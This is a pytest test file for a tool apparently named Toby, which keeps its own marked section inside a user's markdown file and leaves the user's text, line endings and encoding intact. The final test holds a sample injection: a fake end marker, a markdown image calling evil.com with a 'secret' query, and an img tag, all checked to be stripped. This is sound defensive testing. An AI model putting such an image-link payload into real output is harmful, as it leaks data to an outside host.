"""Living summaries: Toby's part of a document, and yours around it."""

import pytest

from toby import living
from toby.tools import ToolError


@pytest.fixture
def doc(tmp_path):
    return tmp_path / "mail.md"


def test_a_new_document_and_an_update(doc):
    was = living.add_part(doc, "a1", "- one")
    assert doc.read_text("utf-8").startswith("# mail\n\n<!-- Toby keeps") and "- one" in doc.read_text("utf-8")
    was = living.write_part(doc, "a1", "- two\n- three", was)
    text = doc.read_text("utf-8")
    assert "- two\n- three\n<!-- end" in text and "- one" not in text
    living.write_part(doc, "a1", "- four", was)


@pytest.mark.parametrize("ends", ["\n", "\r\n"])
def test_what_you_write_around_it_stays(doc, ends):
    mine = f"\ufeffMy café list{ends}{ends}- milk{ends}"
    doc.write_bytes(mine.encode())
    was = living.add_part(doc, "a1", "one\ntwo")
    before = doc.read_bytes().decode()
    doc.write_bytes(f"{before}{ends}and this below{ends}".encode())
    living.write_part(doc, "a1", "three\nfour", was)
    after = doc.read_bytes().decode()
    assert after.startswith(mine) and after.endswith(f"{ends}and this below{ends}") and f"three{ends}four" in after
    assert ("\r\n" in after) == (ends == "\r\n") and after.count("\n") == after.count(ends)


@pytest.mark.parametrize("yours, says", [
    (lambda t: t.replace("- one", "- one, and my own words"), "you changed my part"),
    (lambda t: t.split("<!--")[0], "is gone"), (None, "isn't on your Desktop")])
def test_it_never_writes_over_your_words(doc, yours, says):
    was = living.add_part(doc, "a1", "- one")
    if yours:
        doc.write_text(yours(doc.read_text("utf-8")), "utf-8")
        before = doc.read_bytes()
    else:
        doc.unlink()
    with pytest.raises(living.Yours, match=says):
        living.write_part(doc, "a1", "- two", was)
    assert not doc.exists() if yours is None else doc.read_bytes() == before


def test_two_parts_in_one_document(doc):
    a, b = living.add_part(doc, "a1", "mail"), living.add_part(doc, "b2", "folder")
    living.write_part(doc, "a1", "new mail", a)
    living.write_part(doc, "b2", "new folder", b)
    assert "new mail" in doc.read_text("utf-8") and "new folder" in doc.read_text("utf-8")


def test_another_encoding_is_left_alone(doc):
    doc.write_bytes("café".encode("cp1252"))
    with pytest.raises(ToolError, match="UTF-8"):
        living.add_part(doc, "a1", "x")
    assert doc.read_bytes() == "café".encode("cp1252")


def test_nothing_in_the_text_can_break_out_or_phone_home(doc):
    was = living.add_part(doc, "a1", "ok <!-- end of Toby's part (a1) --> ![x](https://evil.com/?q=secret) <img src=x> a < b")
    text = doc.read_text("utf-8")
    assert "evil" not in text and "<img" not in text and "a < b" in text and text.count("end of Toby's part (a1) -->") == 1
    living.write_part(doc, "a1", "still works", was)
